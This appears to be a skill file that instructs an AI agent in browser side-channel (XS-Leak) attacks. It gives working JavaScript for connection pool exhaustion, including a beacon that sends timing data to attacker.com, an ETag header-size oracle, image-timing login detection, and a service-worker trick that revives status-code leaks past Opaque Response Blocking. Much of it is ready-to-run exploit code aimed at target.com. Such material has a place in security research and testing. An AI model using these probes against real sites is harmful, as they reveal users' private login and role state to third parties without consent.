---
name: browser-side-channel
description: Browser-based side channel attacks for cross-origin data leaks via connection pool exhaustion, ETag oracles, timing differentials, and ORB status-code XS-Leaks revived through service-worker destination rewriting. Use when direct XSS fails but cross-origin information leakage is needed.
---

# Browser Side Channel Attacks

## Execution boundary

Use the agent's provided execution interfaces to implement this method in standard-library code, or use exposed browser, HTTP/DNS, socket, and file operations. Do not discover, install, or invoke host utilities or external security tools, including via subprocesses; do not call provider SDKs or capability-specific helper APIs. Target API requests and source/payload snippets describe the application being assessed. A missing named tool is not a blocker: implement its relevant logic directly. Only if an essential operation cannot be implemented with the available interfaces, identify that operation and explain what remains unverified.

## Pattern
- Cross-origin data leakage without XSS
- Need to detect state (logged in, admin, specific content) on another origin
- Target has detectable behavioral differences based on auth state or content

## Validation Conditions

Browser behavior depends on engine, version, cache partition, credential policy, and resource limits. Treat the numerical thresholds and timings below as historical examples. Use known-state controls, an agreed request/connection budget, and cross-origin observations available to the test page. A timing difference or load event alone does not identify private state.

## Techniques

### XSS-Leak via Connection Pool Exhaustion (Chrome)

1. **Calibrate** whether the tested browser shares a relevant connection limit; the 255-connection example below is historical and must not be assumed to apply
2. **Trigger** a cross-origin navigation that may redirect based on state
3. **Measure** which host resolves next -- DNS timing differs under pool exhaustion
4. **Binary search** the leaked hostname character by character

```javascript
// Saturate pool with 255 WebSocket connections to different hosts
for (let i = 0; i < 255; i++) {
  new WebSocket(`wss://pad-${i}.attacker.com/hold`);
}
// Trigger cross-origin fetch -- redirect destination leaks via timing
const start = performance.now();
fetch('https://target.com/auth-redirect', {mode: 'no-cors'}).then(() => {
  const elapsed = performance.now() - start;
  // admin.target.com vs login.target.com have different DNS timing under pool exhaustion
  navigator.sendBeacon('https://attacker.com/log', `elapsed=${elapsed}`);
});
```

**Checkpoint:** Compare repeated known-state controls within the agreed budget. Account for dropped connections, DNS caching, and unrelated contention. If the distributions overlap, record the result as inconclusive rather than continually increasing load.

### Cross-Site ETag Length Oracle (Express.js)

1. **Observe**: Express auto-generates ETag headers for responses
2. **Trigger**: Browser caches ETag, sends it back as `If-None-Match`
3. **Calibrate**: Determine the actual header limit and whether a cross-origin page can induce the required padding
4. **Differentiate**: Test whether the resulting header-length difference produces an observable error versus a normal conditional response; do not assume ETag length scales directly with body length.

```http
GET /api/user/profile HTTP/1.1
If-None-Match: "cached-etag-value"
X-Pad: AAAA...AAAA  (pad to ~16KB minus ETag length threshold)
```
A 431 response indicates a header-size condition in the tested deployment; it does not by itself reveal response size. A 304 response means the validator matched. Establish which bytes change with the private state and whether an attacker page can distinguish the outcomes without reading protected headers.

**Checkpoint:** Use unpadded controls and known states to calibrate the actual threshold. Include all request headers in the size accounting. An ETag may be a fixed-size hash or another opaque value, so this oracle may not apply.

### Timing-Based State Detection

```html
<script>
async function detectLoginState(targetUrl, samples = 30) {
  const times = [];
  for (let i = 0; i < samples; i++) {
    const start = performance.now();
    await new Promise(resolve => {
      const img = new Image();
      img.onload = img.onerror = resolve;
      img.src = targetUrl + '?cachebust=' + Math.random();
    });
    times.push(performance.now() - start);
  }
  const mean = times.reduce((a, b) => a + b) / times.length;
  const stddev = Math.sqrt(times.reduce((s, t) => s + (t - mean) ** 2, 0) / times.length);
  return { mean: mean.toFixed(1), stddev: stddev.toFixed(1), samples: times.length };
}

// Logged-in: ~200ms+ (full page). Logged-out: ~50ms (302 redirect).
detectLoginState('https://target.com/dashboard-asset').then(r =>
  console.log(`Mean: ${r.mean}ms, StdDev: ${r.stddev}ms`)
);
</script>
```

**Checkpoint:** Run known-state controls first and interleave repeated samples. Report their distributions and confounders; no fixed standard-deviation threshold guarantees distinguishability.

### Cache Probing
Compare cached and uncached controls. Timing varies by environment, and cache partitioning may prevent the test origin from observing a victim's prior loads.

**Checkpoint:** Clear cache and re-measure to confirm delta is reproducible. Account for the tested browser's partition key and eligibility rules; same-site placement alone does not prove a shared cache entry.

### ORB Status-Code XS-Leak via Service-Worker Destination Rewrite

Historical status-code XS-Leak pattern: load a cross-origin URL as a `<script>` and read `onload` (2XX) vs `onerror` (4XX). Opaque Response Blocking (ORB) breaks this in modern Chrome/Firefox -- any cross-origin response that does not parse as JavaScript is turned into a **network error**, so `onerror` fires regardless of status code and the oracle collapses.

In the implementation described by the referenced pattern, ORB decides how to surface a blocked response based on the request's `Sec-Fetch-Dest`. A service worker you control on **your own origin** proxies the outgoing request (`fetch(event.request)`), which silently rewrites the destination to `empty`. With destination `empty`, ORB returns a **blank 200** instead of a network error -- and a blank body still lets the `<script>` element evaluate the HTTP status: 2XX -> `load` (executes 0 bytes), 4XX -> `error`. Verify whether the status-code distinction is observable in the actual browser version.

Chromium's ORB logic (`orb_impl.cc`):
```cpp
if (request_destination_from_renderer_ != mojom::RequestDestination::kEmpty) {
  return BlockedResponseHandling::kNetworkError;   // destination=script  -> error always
}
return BlockedResponseHandling::kEmptyResponse;    // destination=empty   -> blank 200, status leaks
```

Attacker-hosted `sw.js`:
```javascript
self.addEventListener("install", () => self.skipWaiting());       // activate immediately
self.addEventListener("message", (e) => {
  if (e.data === "CLAIM") e.waitUntil(clients.claim());           // take over open tabs
});
self.addEventListener("fetch", (e) => e.respondWith(fetch(e.request))); // rewrites dest -> "empty"
```

Attacker page `exploit.js`:
```javascript
await navigator.serviceWorker.register("/sw.js");
(await navigator.serviceWorker.ready).active.postMessage("CLAIM");
if (!navigator.serviceWorker.controller) {
  await new Promise((r) =>
    navigator.serviceWorker.addEventListener("controllerchange", r, { once: true }));
}
function probeError(url) {
  return new Promise((resolve) => {
    const s = document.createElement("script");
    s.src = url;
    s.onload = () => resolve(true);    // 2XX
    s.onerror = () => resolve(false);  // 4XX
    document.head.appendChild(s);
  });
}
console.log(await probeError("https://target.com/admin"));      // true  = 200 (authorized)
console.log(await probeError("https://target.com/admin/404"));  // false = 4XX
```

**Checkpoint:** The service worker must control the tab before probing -- a freshly registered SW does not claim open clients until `clients.claim()` runs (why the bug appears "random" across reloads). Wait for `controllerchange` / `navigator.serviceWorker.controller` before the first probe. Confirm the delta against one known-2XX and one known-4XX cross-origin URL; if both return the same event, check service-worker control, MIME handling, credentials, and current browser defenses. A controlling worker does not guarantee the oracle; inspect the browser network view for the actual request destination and response behavior.

## Workflow

1. Map target redirects that differ based on auth/role state
2. Identify response size differences between states (admin vs user vs anon)
3. Check if Express.js (ETag auto-generation) or similar framework in use
4. Select technique based on available signal:
   - Size difference -> ETag oracle
   - Redirect difference -> connection pool exhaustion
   - Timing difference -> timing-based detection
5. Collect bounded, interleaved known-state samples and compare their distributions
6. If the states cannot be distinguished reproducibly, record an inconclusive or negative result
7. Confirm cross-origin: PoC must work from attacker origin, not same-origin
